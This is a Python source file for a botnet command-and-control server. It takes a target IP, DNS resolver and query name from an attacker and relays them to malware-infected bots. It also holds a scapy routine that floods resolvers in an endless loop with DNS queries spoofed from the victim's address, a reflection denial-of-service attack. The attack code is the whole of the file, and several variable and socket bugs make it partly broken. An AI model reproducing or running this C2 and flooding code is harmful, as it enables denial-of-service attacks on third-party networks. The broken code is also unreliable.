"""
This is the server which the hacker connects to to give instructions on which target to attack and how to execute the attack.
The "bots" which are infected with the malware will also connect to this server to receive instructions
"""

import socket
from scapy.all import *
import threading
import sys

class Server:
    
    host: str
    hack_port: int
    bot_port: int
    botnets: list
    
    def __init__(self, host: str, hack_port: int, bot_port: int) -> None:
        self.host = host
        self.hack_port = hack_port
        self.bot_port = bot_port
        self.botnet_thread = Thread(target=self.botnetConn)
        self.botnet_thread.start()
        self.botnet_socket = None
        self.botnets = []

        self.target_IP = None
        self.resolver_IP = None
        self.query = None
    
    def start_server(self):
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.bind((self.host, self.hack_port))
        s.listen(1)
        while True:
            soc, _ = s.accept()
            soc.send("Connection established.\n".encode())

            soc.send("Write target IP:\n".encode())
            self.target_IP = soc.recv(1024)
            if not self.isIPv4(target_IP):
                soc.send("Invalid IP, closing connection.\n".encode())
                soc.shutdown(socket.SHUT_RDWR)
                soc.close()
                continue

            soc.send("Write DNS server/resolver IP to use:\n".encode())
            self.resolver_IP = soc.recv(1024)
            if not self.isIPv4(resolver_IP):
                soc.send("Invalid IP, closing connection.\n".encode())
                soc.shutdown(socket.SHUT_RDWR)
                soc.close()
                continue

            soc.send("Write query name to use:\n".encode())
            self.query = soc.recv(1024)

            self.send_to_bots()


    def execute_attack(zelf, target_IP, resolver, query):
            while True:
                packet = IP(src=target_IP.decode(), dst=resolver.decode()) / \
                        UDP(dport=(53)) / \
                        DNS(qd=DNSQR(qname=query.decode()))

                send(packet, verbose=True)


    def isIPv4(self, ip: bytes) -> bool:
        try:
            socket.inet_aton(ip.decode().strip())
            return True
        except (UnicodeDecodeError, socket.error):
            return False


    def botnetConn(self):
        print("botnetConn started")
        self.botnet_socket = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        self.botnet_socket.bind((self.host, self.bot_port))
        while True:
            msg, bot_adr = self.botnet_socket.recvfrom(1024)
            self.botnets.append(bot_adr)
            print(bot_adr)

    def send_to_bots(self):
        s = self.botnet_socket
        for adr in self.botnets:
            s.connect(adr)

            s.send(f"{self.target_IP}\n{self.resolver_IP}\n{self.query}\n".encode())

